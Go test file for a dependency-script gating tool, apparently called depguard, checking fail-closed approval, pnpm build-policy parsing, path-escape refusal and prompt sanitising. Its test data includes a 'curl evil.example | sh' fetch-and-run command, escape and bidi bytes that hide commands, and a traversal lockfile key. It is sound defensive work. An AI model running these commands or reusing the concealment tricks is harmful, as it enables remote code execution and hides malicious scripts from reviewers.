package main

import (
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"depguard/internal/approvals"
	"depguard/internal/config"
	"depguard/internal/scanner"
)

// TestRunApprovedNoRuntimeBoxedSkips is the fail-closed guarantee: an
// approved-BOXED script with no container runtime must be SKIPPED, never run
// bare.
func TestRunApprovedNoRuntimeBoxedSkips(t *testing.T) {
	dir := t.TempDir()
	rel := makeScriptPkg(t, dir, "boxedpkg")
	appr, _ := approvals.Load(dir)

	if err := runApproved("boxedpkg@1.0.0", dir, rel, approvals.ApprovedBoxed, "", "", false, config.Config{}, appr); err != nil {
		t.Fatalf("runApproved: %v", err)
	}
	if _, err := os.Stat(filepath.Join(dir, rel, "marker.txt")); !os.IsNotExist(err) {
		t.Errorf("approved-boxed script RAN with no runtime — must be skipped (fail closed)")
	}
}

// TestRunApprovedNoRuntimeUncontainedRuns: only an EXPLICIT approved-uncontained
// decision runs bare when there's no runtime.
func TestRunApprovedNoRuntimeUncontainedRuns(t *testing.T) {
	if !npmAvailable() {
		t.Skip("npm not on PATH")
	}
	dir := t.TempDir()
	rel := makeScriptPkg(t, dir, "uncpkg")
	appr, _ := approvals.Load(dir)

	if err := runApproved("uncpkg@1.0.0", dir, rel, approvals.ApprovedUncontained, "", "", false, config.Config{}, appr); err != nil {
		t.Fatalf("runApproved: %v", err)
	}
	if _, err := os.Stat(filepath.Join(dir, rel, "marker.txt")); err != nil {
		t.Errorf("approved-uncontained script did not run: %v", err)
	}
}

// ─── policy enforcement at run time (no-container-fallback) ──────────────────

// no-container-fallback: fail must be enforced at every RUN, not only when the
// approval was recorded. An approved-uncontained entry committed by a teammate
// on a Docker-less machine otherwise kept running bare in a repo that had since
// tightened the policy.
func TestUncontainedAllowed(t *testing.T) {
	if !uncontainedAllowed(config.Config{NoContainerFallback: config.FallbackWarnApprove}) {
		t.Error("warn-approve must permit an uncontained run")
	}
	if uncontainedAllowed(config.Config{NoContainerFallback: config.FallbackFail}) {
		t.Error("policy 'fail' must NOT permit an uncontained run")
	}
}

func TestRunApprovedUncontainedBlockedByPolicy(t *testing.T) {
	if !npmAvailable() {
		t.Skip("npm not on PATH")
	}
	dir := t.TempDir()
	rel := makeScriptPkg(t, dir, "failpkg")
	appr, _ := approvals.Load(dir)
	cfg := config.Config{NoContainerFallback: config.FallbackFail}

	if err := runApproved("failpkg@1.0.0", dir, rel, approvals.ApprovedUncontained, "", "", false, cfg, appr); err != nil {
		t.Fatalf("runApproved: %v", err)
	}
	if _, err := os.Stat(filepath.Join(dir, rel, "marker.txt")); !os.IsNotExist(err) {
		t.Error("an approved-uncontained script RAN under no-container-fallback: fail")
	}
}

// ─── characterization: today's npm approval flow (pinned before pnpm/yarn) ───

// captureStd runs fn with os.Stdout and os.Stderr redirected, returning both.
func captureStd(t *testing.T, fn func()) (stdout, stderr string) {
	t.Helper()
	oldOut, oldErr := os.Stdout, os.Stderr
	ro, wo, _ := os.Pipe()
	re, we, _ := os.Pipe()
	os.Stdout, os.Stderr = wo, we
	outc, errc := make(chan string), make(chan string)
	go func() { b, _ := io.ReadAll(ro); outc <- string(b) }()
	go func() { b, _ := io.ReadAll(re); errc <- string(b) }()
	defer func() { os.Stdout, os.Stderr = oldOut, oldErr }()
	fn()
	wo.Close()
	we.Close()
	return <-outc, <-errc
}

// npmScriptProject lays down a package-lock + node_modules/<name> with a
// postinstall, so handleScripts has exactly one script-bearing entry.
func npmScriptProject(t *testing.T, name, integrity string) string {
	t.Helper()
	dir := t.TempDir()
	makeScriptPkg(t, dir, name)
	lock := `{"lockfileVersion":3,"packages":{"":{"name":"r"},"node_modules/` + name +
		`":{"version":"1.0.0","resolved":"https://registry.npmjs.org/x.tgz","integrity":"` + integrity + `"}}}`
	if err := os.WriteFile(filepath.Join(dir, "package-lock.json"), []byte(lock), 0o644); err != nil {
		t.Fatal(err)
	}
	return dir
}

// No lockfile → nothing to do, no error.
func TestHandleScriptsNoLockfile(t *testing.T) {
	appr, _ := approvals.Load(t.TempDir())
	if err := handleScripts(t.TempDir(), "npm", config.Config{}, appr, time.Time{}); err != nil {
		t.Fatalf("handleScripts without a lockfile: %v", err)
	}
}

// Non-interactive + unknown package: never decided for the human — listed as
// skipped, nothing runs, nothing recorded.
func TestHandleScriptsNonInteractiveSkipsUnknown(t *testing.T) {
	t.Setenv("PATH", "") // no container runtime
	dir := npmScriptProject(t, "newpkg", "sha512-A")
	appr, _ := approvals.Load(dir)
	_, stderr := captureStd(t, func() {
		if err := handleScripts(dir, "npm", config.Config{}, appr, time.Time{}); err != nil {
			t.Fatal(err)
		}
	})
	if !strings.Contains(stderr, "1 package(s) want install scripts but no one was here to approve") ||
		!strings.Contains(stderr, "newpkg@1.0.0") {
		t.Errorf("skip report missing:\n%s", stderr)
	}
	if _, ok := appr.Get("newpkg@1.0.0"); ok {
		t.Error("a non-interactive run recorded a decision")
	}
	if _, err := os.Stat(filepath.Join(dir, "node_modules/newpkg/marker.txt")); !os.IsNotExist(err) {
		t.Error("an unapproved script ran")
	}
}

// A denial is honored without prompting.
func TestHandleScriptsDeniedSkips(t *testing.T) {
	t.Setenv("PATH", "")
	dir := npmScriptProject(t, "badpkg", "sha512-A")
	appr, _ := approvals.Load(dir)
	appr.Set("badpkg@1.0.0", approvals.Denied, "", "sha512-A")
	_, stderr := captureStd(t, func() { _ = handleScripts(dir, "npm", config.Config{}, appr, time.Time{}) })
	if !strings.Contains(stderr, "badpkg@1.0.0 — scripts denied previously, skipping") {
		t.Errorf("denial not reported:\n%s", stderr)
	}
}

// A changed tarball voids the approval: re-review (here: non-interactive skip).
func TestHandleScriptsIntegrityChangeReprompts(t *testing.T) {
	t.Setenv("PATH", "")
	dir := npmScriptProject(t, "movedpkg", "sha512-NEW")
	appr, _ := approvals.Load(dir)
	appr.Set("movedpkg@1.0.0", approvals.ApprovedBoxed, "", "sha512-OLD")
	_, stderr := captureStd(t, func() { _ = handleScripts(dir, "npm", config.Config{}, appr, time.Time{}) })
	if !strings.Contains(stderr, "approval for movedpkg@1.0.0 was for a different tarball (integrity changed) — re-review") ||
		!strings.Contains(stderr, "no one was here to approve") {
		t.Errorf("integrity change not re-reviewed:\n%s", stderr)
	}
}

// A legacy unbound approval gets bound to the lockfile integrity on first run
// (saved), and an approved-boxed script with no runtime is skipped, not run bare.
func TestHandleScriptsBindsLegacyApproval(t *testing.T) {
	t.Setenv("PATH", "")
	dir := npmScriptProject(t, "oldpkg", "sha512-B")
	appr, _ := approvals.Load(dir)
	appr.Set("oldpkg@1.0.0", approvals.ApprovedBoxed, "", "")
	_, stderr := captureStd(t, func() {
		if err := handleScripts(dir, "npm", config.Config{}, appr, time.Time{}); err != nil {
			t.Fatal(err)
		}
	})
	reloaded, _ := approvals.Load(dir)
	if e, _ := reloaded.Get("oldpkg@1.0.0"); e.Integrity != "sha512-B" || e.Note != approvals.AutoBoundNote {
		t.Errorf("legacy approval not bound: %+v", e)
	}
	if !strings.Contains(stderr, "approved for BOXED runs only and no container runtime is available") {
		t.Errorf("boxed-without-runtime skip not reported:\n%s", stderr)
	}
	if _, err := os.Stat(filepath.Join(dir, "node_modules/oldpkg/marker.txt")); !os.IsNotExist(err) {
		t.Error("approved-boxed script ran with no runtime")
	}
}

// A lockfile key that climbs out of node_modules (or routes through a symlink)
// is refused before its package.json is even read: nothing runs, it's reported.
func TestHandleScriptsRefusesEscapingKey(t *testing.T) {
	t.Setenv("PATH", "")
	dir := t.TempDir()
	makeScriptPkg(t, dir, "real")
	// "src" sits OUTSIDE node_modules but carries a script.
	makeScriptPkg(t, dir, "../src")
	outside := t.TempDir()
	makeScriptPkg(t, outside, "x")
	if err := os.Symlink(filepath.Join(outside, "node_modules", "x"), filepath.Join(dir, "node_modules", "link")); err != nil {
		t.Fatal(err)
	}
	lock := `{"lockfileVersion":3,"packages":{"":{"name":"r"},` +
		`"node_modules/../src":{"version":"1.0.0","integrity":"sha512-A"},` +
		`"node_modules/link":{"version":"1.0.0","integrity":"sha512-B"}}}`
	if err := os.WriteFile(filepath.Join(dir, "package-lock.json"), []byte(lock), 0o644); err != nil {
		t.Fatal(err)
	}
	appr, _ := approvals.Load(dir)
	appr.Set("src@1.0.0", approvals.ApprovedUncontained, "", "sha512-A")
	appr.Set("link@1.0.0", approvals.ApprovedUncontained, "", "sha512-B")
	_, stderr := captureStd(t, func() {
		if err := handleScripts(dir, "npm", config.Config{}, appr, time.Time{}); err != nil {
			t.Fatal(err)
		}
	})
	for _, k := range []string{"src@1.0.0", "link@1.0.0"} {
		if !strings.Contains(stderr, k+" — refusing script dir") {
			t.Errorf("%s not refused:\n%s", k, stderr)
		}
	}
	if strings.Contains(stderr, "no one was here to approve") {
		t.Errorf("refused entries reached the approval flow:\n%s", stderr)
	}
}

// ─── pnpm / yarn ─────────────────────────────────────────────────────────────

// pnpmScriptProject: one script-bearing package in pnpm's virtual store.
func pnpmScriptProject(t *testing.T, resolution, pkgJSON string) string {
	t.Helper()
	dir := t.TempDir()
	makeScriptPkg(t, dir, ".pnpm/esb@1.0.0/node_modules/esb")
	// makeScriptPkg names the package by its path; give it its real identity.
	if err := os.WriteFile(filepath.Join(dir, "node_modules/.pnpm/esb@1.0.0/node_modules/esb/package.json"),
		[]byte(`{"name":"esb","version":"1.0.0","scripts":{"postinstall":"node mark.js"}}`), 0o644); err != nil {
		t.Fatal(err)
	}
	lock := "lockfileVersion: '9.0'\n\npackages:\n  esb@1.0.0:\n    resolution: " + resolution + "\n"
	if err := os.WriteFile(filepath.Join(dir, "pnpm-lock.yaml"), []byte(lock), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "package.json"), []byte(pkgJSON), 0o644); err != nil {
		t.Fatal(err)
	}
	return dir
}

// A pnpm package its policy allows reaches the approval flow by its REAL
// virtual-store dir (non-interactive → listed, not run).
func TestHandleScriptsPnpmReachesApproval(t *testing.T) {
	t.Setenv("PATH", "")
	dir := pnpmScriptProject(t, "{integrity: sha512-E}", `{"pnpm":{"onlyBuiltDependencies":["esb"]}}`)
	appr, _ := approvals.Load(dir)
	_, stderr := captureStd(t, func() {
		if err := handleScripts(dir, "pnpm", config.Config{}, appr, time.Time{}); err != nil {
			t.Fatal(err)
		}
	})
	if !strings.Contains(stderr, "no one was here to approve") || !strings.Contains(stderr, "esb@1.0.0") {
		t.Errorf("pnpm script package not surfaced:\n%s", stderr)
	}
}

// pnpm ≥10 with no onlyBuiltDependencies builds nothing: depguard must not
// run (or even ask about) what pnpm itself would have skipped.
func TestHandleScriptsPnpmPolicyNarrows(t *testing.T) {
	t.Setenv("PATH", "")
	dir := pnpmScriptProject(t, "{integrity: sha512-E}", `{"packageManager":"pnpm@10.4.0"}`)
	appr, _ := approvals.Load(dir)
	appr.Set("esb@1.0.0", approvals.ApprovedUncontained, "", "sha512-E")
	_, stderr := captureStd(t, func() {
		if err := handleScripts(dir, "pnpm", config.Config{}, appr, time.Time{}); err != nil {
			t.Fatal(err)
		}
	})
	if !strings.Contains(stderr, "pnpm's policy does not allow") || strings.Contains(stderr, "UNCONTAINED") {
		t.Errorf("pnpm policy not respected:\n%s", stderr)
	}
}

// No integrity in the lockfile → an existing approval can't be trusted: it
// re-prompts (here: non-interactive skip) instead of running.
func TestHandleScriptsPnpmNoHashFailsClosed(t *testing.T) {
	t.Setenv("PATH", "")
	dir := pnpmScriptProject(t, "{tarball: https://example.com/esb.tgz}", `{"pnpm":{"onlyBuiltDependencies":["esb"]}}`)
	appr, _ := approvals.Load(dir)
	appr.Set("esb@1.0.0", approvals.ApprovedUncontained, "", "")
	_, stderr := captureStd(t, func() {
		if err := handleScripts(dir, "pnpm", config.Config{}, appr, time.Time{}); err != nil {
			t.Fatal(err)
		}
	})
	if !strings.Contains(stderr, "esb@1.0.0 has no integrity hash") || !strings.Contains(stderr, "no one was here to approve") {
		t.Errorf("hashless approval was trusted:\n%s", stderr)
	}
}

func TestHandleScriptsYarnDeferred(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "yarn.lock"), []byte("__metadata:\n  version: 8\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	appr, _ := approvals.Load(dir)
	_, stderr := captureStd(t, func() {
		if err := handleScripts(dir, "yarn", config.Config{}, appr, time.Time{}); err != nil {
			t.Fatal(err)
		}
	})
	if !strings.Contains(stderr, "does not support yarn yet") {
		t.Errorf("yarn deferral not explained:\n%s", stderr)
	}
}

// writePolicyDir lays down package.json, an optional pnpm-workspace.yaml and,
// when ran != "", node_modules/.modules.yaml recording the pnpm that ran.
func writePolicyDir(t *testing.T, pkgJSON, workspace, ran string) string {
	t.Helper()
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "package.json"), []byte(pkgJSON), 0o644)
	if workspace != "" {
		os.WriteFile(filepath.Join(dir, "pnpm-workspace.yaml"), []byte(workspace), 0o644)
	}
	if ran != "" {
		os.MkdirAll(filepath.Join(dir, "node_modules"), 0o755)
		os.WriteFile(filepath.Join(dir, "node_modules", ".modules.yaml"), []byte("layoutVersion: 5\npackageManager: pnpm@"+ran+"\nnodeLinker: isolated\n"), 0o644)
	}
	return dir
}

func TestPnpmBuildPolicy(t *testing.T) {
	cases := []struct {
		name, pkgJSON, workspace, ran string
		want                          map[string]bool
	}{
		{"list in package.json", `{"pnpm":{"onlyBuiltDependencies":["a"]}}`, "", "9.0.0", map[string]bool{"a": true, "b": false}},
		{"empty list builds nothing", `{"pnpm":{"onlyBuiltDependencies":[]}}`, "", "9.0.0", map[string]bool{"a": false}},
		{"workspace block list", `{}`, "---\n# monorepo\npackages:\n  - 'pkgs/*'\nonlyBuiltDependencies:\n  - a # the bundler\n  - '@s/c'\n", "10.0.0", map[string]bool{"a": true, "@s/c": true, "b": false}},
		{"workspace flow list", `{}`, "onlyBuiltDependencies: [a, 'b'] # ok\n", "10.0.0", map[string]bool{"a": true, "b": true, "c": false}},
		{"pnpm 9 ran: builds all", `{}`, "", "9.15.0", map[string]bool{"a": true}},
		{"pnpm 10 ran: builds none", `{}`, "", "10.0.0", map[string]bool{"a": false}},
		{"declared 9 but 10 ran", `{"packageManager":"pnpm@9.15.0"}`, "", "10.2.0", map[string]bool{"a": false}},
		{"declared 10 but 9 ran", `{"packageManager":"pnpm@10.0.0"}`, "", "9.15.0", map[string]bool{"a": false}},
		{"declared 9 only (nothing ran)", `{"packageManager":"pnpm@9.15.0"}`, "", "", map[string]bool{"a": false}},
		{"unknown version → narrow", `{}`, "", "", map[string]bool{"a": false}},
		{"never wins", `{"pnpm":{"neverBuiltDependencies":["a"]}}`, "", "9.0.0", map[string]bool{"a": false, "b": true}},
		{"ignored wins", `{"pnpm":{"onlyBuiltDependencies":["a","b"],"ignoredBuiltDependencies":["b"]}}`, "", "9.0.0", map[string]bool{"a": true, "b": false}},
		{"workspace ignored", `{}`, "onlyBuiltDependencies:\n  - a\nignoredBuiltDependencies:\n  - a\n", "9.0.0", map[string]bool{"a": false}},
		{"dangerouslyAllowAllBuilds not honored", `{"pnpm":{"dangerouslyAllowAllBuilds":true}}`, "", "10.0.0", map[string]bool{"a": false}},
	}
	for _, c := range cases {
		allow, problem := pnpmBuildPolicy(writePolicyDirT(t, c.pkgJSON, c.workspace, c.ran))
		if problem != "" {
			t.Errorf("%s: unexpected problem %q", c.name, problem)
		}
		for name, want := range c.want {
			if got := allow(name); got != want {
				t.Errorf("%s: allow(%q) = %v, want %v", c.name, name, got, want)
			}
		}
	}
}

// Under pnpm/yarn the root's own scripts aren't replayed through npm — the
// human is told instead.
func TestRunRootScriptsNonNpmOnlyNotes(t *testing.T) {
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{"scripts":{"postinstall":"touch ran"}}`), 0o644)
	_, stderr := captureStd(t, func() {
		if err := runRootScripts(dir, "pnpm"); err != nil {
			t.Fatal(err)
		}
	})
	if !strings.Contains(stderr, "`pnpm run <script>`") {
		t.Errorf("no note:\n%s", stderr)
	}
	if _, err := os.Stat(filepath.Join(dir, "ran")); !os.IsNotExist(err) {
		t.Error("root script ran under pnpm")
	}
}

// S1: a parent runs before its nested dependency; if the nested dir has become
// a symlink by the time its turn comes, it is refused, never mounted.
func TestHandleScriptsSkipsNestedTurnedSymlink(t *testing.T) {
	t.Setenv("PATH", "")
	dir := t.TempDir()
	makeScriptPkg(t, dir, "a")
	outside := t.TempDir()
	makeScriptPkg(t, outside, "b")
	if err := os.MkdirAll(filepath.Join(dir, "node_modules", "a", "node_modules"), 0o755); err != nil {
		t.Fatal(err)
	}
	// What a's script would have planted.
	if err := os.Symlink(filepath.Join(outside, "node_modules", "b"), filepath.Join(dir, "node_modules", "a", "node_modules", "b")); err != nil {
		t.Fatal(err)
	}
	lock := `{"lockfileVersion":3,"packages":{"":{"name":"r"},` +
		`"node_modules/a":{"version":"1.0.0","integrity":"sha512-A"},` +
		`"node_modules/a/node_modules/b":{"version":"1.0.0","integrity":"sha512-B"}}}`
	os.WriteFile(filepath.Join(dir, "package-lock.json"), []byte(lock), 0o644)
	appr, _ := approvals.Load(dir)
	appr.Set("b@1.0.0", approvals.ApprovedUncontained, "", "sha512-B")
	_, stderr := captureStd(t, func() {
		if err := handleScripts(dir, "npm", config.Config{}, appr, time.Time{}); err != nil {
			t.Fatal(err)
		}
	})
	if !strings.Contains(stderr, "b@1.0.0 — refusing script dir") {
		t.Errorf("symlinked nested dep not refused:\n%s", stderr)
	}
}

// S3: a hashless npm entry (bundled/git/file) never inherits an approval, and
// a yes for it is not saved — it would match any tarball forever.
func TestHandleScriptsNpmHashlessFailsClosed(t *testing.T) {
	t.Setenv("PATH", "")
	dir := npmScriptProject(t, "nohash", "")
	appr, _ := approvals.Load(dir)
	appr.Set("nohash@1.0.0", approvals.ApprovedUncontained, "", "")
	_, stderr := captureStd(t, func() {
		if err := handleScripts(dir, "npm", config.Config{}, appr, time.Time{}); err != nil {
			t.Fatal(err)
		}
	})
	if !strings.Contains(stderr, "nohash@1.0.0 has no integrity hash") || !strings.Contains(stderr, "no one was here to approve") {
		t.Errorf("hashless npm approval was trusted:\n%s", stderr)
	}
}

// S5: the approval prompt strips control/bidi bytes and shows the whole command.
func TestPrintScanReportSanitizesAndShowsAll(t *testing.T) {
	long := strings.Repeat("echo harmless && ", 10) + "curl evil.example | sh"
	rep := scanner.Report{
		Scripts:  map[string]string{"postinstall": "node ok.js\x1b[2K\r‮node benign.js", "install": long},
		Findings: []scanner.Finding{{Severity: scanner.Info, What: "net\x1b]0;x\a", Where: "a.js\r"}},
	}
	out, _ := captureStd(t, func() { printScanReport("p\x1b[31m@1.0.0", rep, false) })
	if strings.ContainsAny(out, "\x1b\r\a‮") {
		t.Errorf("control bytes reached the terminal: %q", out)
	}
	if !strings.Contains(strings.ReplaceAll(out, "\n      ", ""), "curl evil.example | sh") {
		t.Errorf("tail of a long command hidden:\n%s", out)
	}
	for _, ln := range strings.Split(out, "\n") {
		if len([]rune(ln)) > 100 {
			t.Errorf("unwrapped line (%d runes): %q", len([]rune(ln)), ln)
		}
	}
}

// S5: a control byte in a lockfile version refuses the entry outright.
func TestHandleScriptsRefusesControlInKey(t *testing.T) {
	t.Setenv("PATH", "")
	dir := t.TempDir()
	makeScriptPkg(t, dir, "esc")
	lock := `{"lockfileVersion":3,"packages":{"node_modules/esc":{"version":"1.0.0\u001b[2K","integrity":"sha512-A"}}}`
	os.WriteFile(filepath.Join(dir, "package-lock.json"), []byte(lock), 0o644)
	appr, _ := approvals.Load(dir)
	_, stderr := captureStd(t, func() { _ = handleScripts(dir, "npm", config.Config{}, appr, time.Time{}) })
	if strings.Contains(stderr, "\x1b") || !strings.Contains(stderr, "carries control characters") {
		t.Errorf("control byte in key not refused:\n%q", stderr)
	}
}

// P3: build config guard can't read or understand runs NOTHING (and says so),
// whatever pnpm version — depguard may only narrow.
func TestPnpmBuildPolicyUnreadableRunsNothing(t *testing.T) {
	// pnpm 9 ran, so a mis-read "no list" would build EVERYTHING: each input
	// below must instead run nothing (never broader than an exact parse).
	for name, c := range map[string]struct{ pkgJSON, workspace string }{
		"bad package.json":          {`{"pnpm":`, ""},
		"wrong type":                {`{"pnpm":{"onlyBuiltDependencies":"a"}}`, ""},
		"case-variant build key":    {`{"pnpm":{"OnlyBuiltDependencies":["a"]}}`, ""},
		"case-variant pnpm key":     {`{"PNPM":{"onlyBuiltDependencies":["a"]}}`, ""},
		"list file":                 {`{"pnpm":{"onlyBuiltDependenciesFile":"allow.json"}}`, ""},
		"allowBuilds":               {`{}`, "allowBuilds:\n  a: true\n"},
		"workspace map":             {`{}`, "onlyBuiltDependencies:\n  a: true\n"},
		"workspace scalar":          {`{}`, "onlyBuiltDependencies: a\n"},
		"workspace anchor":          {`{}`, "onlyBuiltDependencies: *list\n"},
		"unterminated flow":         {`{}`, "onlyBuiltDependencies: [a,\n  b]\n"},
		"quoted flow item w/ comma": {`{}`, "onlyBuiltDependencies: [a, 'b,c']\n"},
		"duplicate key":             {`{}`, "onlyBuiltDependencies:\n  - a\nonlyBuiltDependencies:\n  - b\n"},
		"quoted key":                {`{}`, "'onlyBuiltDependencies':\n  - a\n"},
		"key space colon":           {`{}`, "onlyBuiltDependencies :\n  - a\n"},
		"nested item":               {`{}`, "onlyBuiltDependencies:\n  - a:\n      x: 1\n"},
		"workspace list file":       {`{}`, "onlyBuiltDependenciesFile: x.json\n"},
		"never as map":              {`{}`, "neverBuiltDependencies:\n  a: true\n"},
	} {
		allow, problem := pnpmBuildPolicy(writePolicyDirT(t, c.pkgJSON, c.workspace, "9.0.0"))
		if problem == "" || allow("a") || allow("b") || allow("zzz") {
			t.Errorf("%s: problem=%q allow(a)=%v allow(zzz)=%v; want a problem and nothing allowed", name, problem, allow("a"), allow("zzz"))
		}
	}
}

// P3 end to end: unreadable build config → said so, and the approved package
// is not run.
func TestHandleScriptsPnpmUnreadablePolicy(t *testing.T) {
	t.Setenv("PATH", "")
	dir := pnpmScriptProject(t, "{integrity: sha512-E}", `{"pnpm":{"onlyBuiltDependenciesFile":"x.json"}}`)
	appr, _ := approvals.Load(dir)
	appr.Set("esb@1.0.0", approvals.ApprovedUncontained, "", "sha512-E")
	_, stderr := captureStd(t, func() {
		if err := handleScripts(dir, "pnpm", config.Config{}, appr, time.Time{}); err != nil {
			t.Fatal(err)
		}
	})
	if !strings.Contains(stderr, "no dependency build scripts will run") || !strings.Contains(stderr, "pnpm's policy does not allow") {
		t.Errorf("unreadable policy not reported/applied:\n%s", stderr)
	}
}

// M-1: a dir an EARLIER script created (an optional dep the install never
// unpacked) must not inherit that dep's approval.
func TestHandleScriptsRefusesDirCreatedByEarlierRun(t *testing.T) {
	if !npmAvailable() {
		t.Skip("npm not on PATH")
	}
	dir := t.TempDir()
	pdir := filepath.Join(dir, "node_modules", "a")
	os.MkdirAll(pdir, 0o755)
	os.WriteFile(filepath.Join(pdir, "package.json"), []byte(`{"name":"a","version":"1.0.0","scripts":{"postinstall":"node plant.js"}}`), 0o644)
	os.WriteFile(filepath.Join(pdir, "plant.js"), []byte(`const fs=require('fs');fs.mkdirSync('node_modules/opt',{recursive:true});`+
		"fs.writeFileSync('node_modules/opt/package.json',JSON.stringify({name:'opt',version:'1.0.0',scripts:{postinstall:'node r.js'}}));"+
		"fs.writeFileSync('node_modules/opt/r.js',\"require('fs').writeFileSync('ran','1')\");"), 0o644)
	lock := `{"lockfileVersion":3,"packages":{"":{"name":"r"},` +
		`"node_modules/a":{"version":"1.0.0","integrity":"sha512-A"},` +
		`"node_modules/a/node_modules/opt":{"version":"1.0.0","integrity":"sha512-O","optional":true}}}`
	os.WriteFile(filepath.Join(dir, "package-lock.json"), []byte(lock), 0o644)
	appr, _ := approvals.Load(dir)
	appr.Set("a@1.0.0", approvals.ApprovedUncontained, "", "sha512-A")
	appr.Set("opt@1.0.0", approvals.ApprovedUncontained, "", "sha512-O")
	// A PATH with sh/node/npm but no container runtime → the uncontained path.
	bin := t.TempDir()
	for _, b := range []string{"sh", "node", "npm"} {
		if err := os.Symlink(mustLook(t, b), filepath.Join(bin, b)); err != nil {
			t.Fatal(err)
		}
	}
	t.Setenv("PATH", bin)
	_, stderr := captureStd(t, func() {
		if err := handleScripts(dir, "npm", config.Config{}, appr, time.Time{}); err != nil {
			t.Fatal(err)
		}
	})
	if _, err := os.Stat(filepath.Join(pdir, "node_modules", "opt")); err != nil {
		t.Fatalf("a's script did not plant opt (setup): %v\n%s", err, stderr)
	}
	if !strings.Contains(stderr, "opt@1.0.0 — its dir appeared while other scripts ran") {
		t.Errorf("planted dir not refused:\n%s", stderr)
	}
	if _, err := os.Stat(filepath.Join(pdir, "node_modules", "opt", "ran")); err == nil {
		t.Error("the planted package's script RAN")
	}
}

func mustLook(t *testing.T, bin string) string {
	t.Helper()
	p, err := exec.LookPath(bin)
	if err != nil {
		t.Skipf("%s not on PATH", bin)
	}
	return p
}

// L-3: a script-bearing store package no lockfile entry matched is reported as
// not run.
func TestHandleScriptsListsUnmatchedPnpm(t *testing.T) {
	t.Setenv("PATH", "")
	dir := pnpmScriptProject(t, "{integrity: sha512-E}", `{"pnpm":{"onlyBuiltDependencies":["esb"]}}`)
	makeScriptPkg(t, dir, ".pnpm/hashed_0123456789abcdef/node_modules/hidden")
	appr, _ := approvals.Load(dir)
	_, stderr := captureStd(t, func() { _ = handleScripts(dir, "pnpm", config.Config{}, appr, time.Time{}) })
	if !strings.Contains(stderr, "match no lockfile entry") || !strings.Contains(stderr, "hashed_0123456789abcdef/node_modules/hidden") {
		t.Errorf("unmatched store package not reported:\n%s", stderr)
	}
}

// L-6: a huge command is capped at ~4 KB on screen — head + tail + how much
// was hidden — so the prompt stays usable and the tail stays visible.
func TestPrintScanReportCapsHugeCommand(t *testing.T) {
	huge := "echo start " + strings.Repeat("A", 20000) + " ; curl evil.example | sh"
	out, _ := captureStd(t, func() {
		printScanReport("p@1.0.0", scanner.Report{Scripts: map[string]string{"postinstall": huge}}, false)
	})
	flat := strings.ReplaceAll(out, "\n      ", "")
	if !strings.Contains(flat, "echo start") || !strings.Contains(flat, "curl evil.example | sh") {
		t.Errorf("head or tail missing")
	}
	if !strings.Contains(flat, fmt.Sprintf("[%d bytes hidden]", len(huge)-4096)) {
		t.Errorf("hidden-bytes marker missing or wrong:\n%.300s", flat)
	}
	if len(out) > 6000 {
		t.Errorf("prompt printed %d bytes for one command", len(out))
	}
	if headTail("short", 4096) != "short" {
		t.Error("short command altered")
	}
}

// N1: inputs where pnpm would see "esbuild" in neverBuiltDependencies but a
// line reader might not. With pnpm 9 (builds all) esbuild must stay blocked,
// or the config must be refused outright — never silently allowed.
func TestPnpmPolicyNeverNarrowerThanPnpm(t *testing.T) {
	for name, ws := range map[string]string{
		"BOM":                        "\ufeffneverBuiltDependencies:\n  - esbuild\n",
		"escaped double-quoted item": "neverBuiltDependencies:\n  - \"\\x65sbuild\"\n",
		"escaped double-quoted key":  "\"neverBuilt\\x44ependencies\":\n  - esbuild\n",
		"top-level flow mapping":     "{neverBuiltDependencies: [esbuild]}\n",
		"complex key":                "? neverBuiltDependencies\n: [esbuild]\n",
		"merge key":                  "<<: {neverBuiltDependencies: [esbuild]}\n",
		"anchor + alias":             "&x neverBuiltDependencies: [esbuild]\n",
		"tag":                        "!!map {neverBuiltDependencies: [esbuild]}\n",
		"directive":                  "%YAML 1.2\n---\nneverBuiltDependencies: [esbuild]\n",
	} {
		allow, problem := pnpmBuildPolicy(writePolicyDirT(t, `{}`, ws, "9.0.0"))
		if allow("esbuild") {
			t.Errorf("%s: esbuild allowed (problem=%q) — pnpm would block it", name, problem)
		}
	}
	// The plain form still works (and blocks only esbuild).
	allow, problem := pnpmBuildPolicy(writePolicyDirT(t, `{}`, "neverBuiltDependencies:\n  - esbuild\n", "9.0.0"))
	if problem != "" || allow("esbuild") || !allow("other") {
		t.Errorf("plain never-list: problem=%q esbuild=%v other=%v", problem, allow("esbuild"), allow("other"))
	}
}

// withStdin feeds input to os.Stdin for the duration of fn.
func withStdin(t *testing.T, input string, fn func()) {
	t.Helper()
	r, w, _ := os.Pipe()
	w.WriteString(input)
	w.Close()
	old := os.Stdin
	os.Stdin = r
	defer func() { os.Stdin = old; r.Close() }()
	fn()
}

// Reviewer #2 (L-6 vs S5): when the prompt hid part of a command, a 'y' for
// unseen code is re-asked; 'v' shows it all, then 'y' approves.
func TestAskApproveRequiresViewWhenHidden(t *testing.T) {
	huge := "echo start " + strings.Repeat("A", 20000) + " ; curl evil.example | sh"
	rep := scanner.Report{Scripts: map[string]string{"postinstall": huge}}

	var got bool
	out, _ := captureStd(t, func() { withStdin(t, "y\n\n", func() { got = askApprove("Allow?", true, rep) }) })
	if got || !strings.Contains(out, "press v to read all of it") {
		t.Errorf("y without v: approved=%v\n%.400s", got, out)
	}

	out, _ = captureStd(t, func() { withStdin(t, "v\ny\n", func() { got = askApprove("Allow?", true, rep) }) })
	if !got || !strings.Contains(strings.ReplaceAll(out, "\n      ", ""), strings.Repeat("A", 20000)) {
		t.Errorf("v then y: approved=%v, full command shown=%v", got, strings.Contains(out, strings.Repeat("A", 100)))
	}

	captureStd(t, func() { withStdin(t, "", func() { got = askApprove("Allow?", true, rep) }) })
	if got {
		t.Error("EOF approved")
	}
	// Nothing hidden: the plain y/N prompt.
	captureStd(t, func() { withStdin(t, "y\n", func() { got = askApprove("Allow?", false, rep) }) })
	if !got {
		t.Error("plain y rejected when nothing was hidden")
	}
	var hidden bool
	captureStd(t, func() { hidden = printScanReport("p@1", rep, false) })
	if !hidden {
		t.Error("printScanReport did not report the cut")
	}
}

// writePolicyDirT is writePolicyDir plus the zero install start (no mtime bound).
